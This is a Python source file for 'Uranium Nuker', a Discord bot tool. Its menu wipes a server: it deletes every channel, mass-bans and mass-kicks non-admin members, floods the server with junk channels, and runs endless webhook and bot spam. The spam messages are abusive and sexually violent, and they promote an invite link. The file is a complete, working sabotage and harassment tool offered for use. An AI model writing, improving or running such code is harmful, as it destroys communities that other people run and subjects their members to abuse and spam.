import os
import sys
import asyncio
import importlib
import random

REQUIREMENTS = ["discord.py", "aiohttp", "colorama"]

def install_requirements():
    print("[+] Installing Requirements...")
    os.system(f"{sys.executable} -m pip install {' '.join(REQUIREMENTS)}")
    print("[+] Done!\n")

def import_requirements():
    try:
        discord = importlib.import_module("discord")
        commands = importlib.import_module("discord.ext.commands")
        aiohttp = importlib.import_module("aiohttp")
        colorama = importlib.import_module("colorama")
    except:
        install_requirements()
        discord = importlib.import_module("discord")
        commands = importlib.import_module("discord.ext.commands")
        aiohttp = importlib.import_module("aiohttp")
        colorama = importlib.import_module("colorama")

    init = getattr(colorama, "init")
    Fore = getattr(colorama, "Fore")
    Style = getattr(colorama, "Style")
    return discord, commands, aiohttp, init, Fore, Style

discord, commands, aiohttp, init, Fore, Style = import_requirements()
init(autoreset=True)

# ===================== ASCII =====================
print(Fore.MAGENTA + Style.BRIGHT + r"""
   ██╗   ██╗██████╗  █████╗ ███╗   ██╗██╗██╗   ██╗███╗   ███╗
   ██║   ██║██╔══██╗██╔══██╗████╗  ██║██║██║   ██║████╗ ████║
   ██║   ██║██████╔╝███████║██╔██╗ ██║██║██║   ██║██╔████╔██║
   ██║   ██║██╔══██╗██╔══██║██║╚██╗██║██║██║   ██║██║╚██╔╝██║
   ╚██████╔╝██║  ██║██║  ██║██║ ╚████║██║╚██████╔╝██║ ╚═╝ ██║
    ╚═════╝ ╚═╝  ╚═╝╚═╝  ╚═╝╚═╝  ╚═══╝╚═╝ ╚═════╝ ╚═╝     ╚═╝
""" + Fore.BLUE + Style.BRIGHT + """
                  U R A N I U M   N U K E R
           Made By Piyush / Team Victims
""")

intents = discord.Intents.all()
bot = commands.Bot(command_prefix=".", intents=intents, help_command=None)
bot.remove_command('help')

guild_id = None

@bot.event
async def on_ready():
    global guild_id
    print(Fore.GREEN + f"[+] Logged in as: {bot.user}")
    print(Fore.GREEN + "[+] Administrator Permission Required")
    await show_menu()

async def show_menu():
    while True:
        print(Fore.MAGENTA + "\n{1}. Full Nuke Server")
        print(Fore.MAGENTA + "{2}. Mass Ban")
        print(Fore.MAGENTA + "{3}. Mass Kick")
        print(Fore.MAGENTA + "{4}. Delete All Channels")
        print(Fore.MAGENTA + "{5}. Create Channels")
        print(Fore.MAGENTA + "{6}. Non-Stop Bot + 1 Webhook Spam")
        print(Fore.RED + "{0}. Exit")

        choice = input(Fore.CYAN + "\n[+] Select Option: " + Fore.WHITE)

        if choice == "1":
            await full_nuke()
        elif choice == "2":
            await mass_ban()
        elif choice == "3":
            await mass_kick()
        elif choice == "4":
            await delete_all_channels()
        elif choice == "5":
            await create_channels()
        elif choice == "6":
            await bot_webhook_spam()
        elif choice == "0":
            print(Fore.RED + "[-] Exiting...")
            await bot.close()
            sys.exit()

# ===================== FULL NUKE =====================
async def full_nuke():
    global guild_id
    guild = bot.get_guild(guild_id) if guild_id else bot.guilds[0]
    print(Fore.RED + f"[+] Starting Full Nuke on {guild.name}")

    await delete_all_channels()
    await create_channels()
    await bot_webhook_spam()
    print(Fore.GREEN + "[+] Full Nuke Completed")

# ===================== CREATE CHANNELS =====================
async def create_channels():
    guild = bot.get_guild(guild_id) if guild_id else bot.guilds[0]
    print(Fore.YELLOW + "[+] Creating Channels...")
    for i in range(35):
        try:
            await guild.create_text_channel(f"uranium-{i}")
            print(Fore.GREEN + f"[+] Created: uranium-{i}")
            await asyncio.sleep(0.18)
        except:
            pass
    print(Fore.GREEN + "[+] Channel Creation Completed")

# ===================== DELETE ALL CHANNELS =====================
async def delete_all_channels():
    guild = bot.get_guild(guild_id) if guild_id else bot.guilds[0]
    print(Fore.RED + "[+] Deleting All Channels...")
    for ch in guild.channels:
        try:
            await ch.delete()
            await asyncio.sleep(0.22)
        except:
            pass
    print(Fore.GREEN + "[+] All Channels Deleted")

# ===================== MASS BAN =====================
async def mass_ban():
    guild = bot.get_guild(guild_id) if guild_id else bot.guilds[0]
    print(Fore.RED + "[+] Mass Ban Started...")
    count = 0
    for member in guild.members:
        if member.guild_permissions.administrator or member == guild.owner:
            continue
        try:
            await member.ban(reason="Uranium")
            print(Fore.GREEN + f"[-] Banned: {member}")
            count += 1
            await asyncio.sleep(0.25)
        except:
            pass
    print(Fore.GREEN + f"[+] Mass Ban Completed | Total: {count}")

# ===================== MASS KICK =====================
async def mass_kick():
    guild = bot.get_guild(guild_id) if guild_id else bot.guilds[0]
    print(Fore.RED + "[+] Mass Kick Started...")
    count = 0
    for member in guild.members:
        if member.guild_permissions.administrator or member == guild.owner:
            continue
        try:
            await member.kick(reason="Uranium")
            print(Fore.GREEN + f"[-] Kicked: {member}")
            count += 1
            await asyncio.sleep(0.25)
        except:
            pass
    print(Fore.GREEN + f"[+] Mass Kick Completed | Total: {count}")

# ===================== NON-STOP BOT + 1 WEBHOOK SPAM =====================
async def bot_webhook_spam():
    guild = bot.get_guild(guild_id) if guild_id else bot.guilds[0]
    messages = [
        "@here raped by the Victims https://discord.gg/VxTKuXYkp",
        "@everyone Cry Hard Hoes https://discord.gg/VxTKuXYkp",
        "@here seized By Victims https://discord.gg/VxTKuXYkp",
        "@here Join The Real Power https://discord.gg/VxTKuXYkp"
    ]

    print(Fore.YELLOW + "[+] Starting Non-Stop Bot + 1 Webhook Spam in All Channels...")

    for channel in guild.text_channels:
        try:
            webhook = await channel.create_webhook(name="uranium")
            bot.loop.create_task(nonstop_webhook_spam(webhook, messages))
        except:
            pass

    bot.loop.create_task(nonstop_bot_spam(guild, messages))

async def nonstop_webhook_spam(webhook, messages):
    while True:
        try:
            await webhook.send(random.choice(messages))
            await asyncio.sleep(0.23)
        except:
            await asyncio.sleep(0.6)

async def nonstop_bot_spam(guild, messages):
    while True:
        for channel in guild.text_channels:
            try:
                await channel.send(random.choice(messages))
                await asyncio.sleep(0.26)
            except:
                await asyncio.sleep(0.8)
        await asyncio.sleep(0.05)  # Very small delay between cycles

# ===================== RUN =====================
if __name__ == "__main__":
    print(Fore.CYAN + "\n[+] Enter Bot Token: ", end="")
    token = input()
    
    print(Fore.CYAN + "[+] Enter Guild ID: ", end="")
    guild_id = int(input())

    try:
        bot.run(token)
    except Exception as e:
        print(Fore.RED + f"[-] Error: {e}")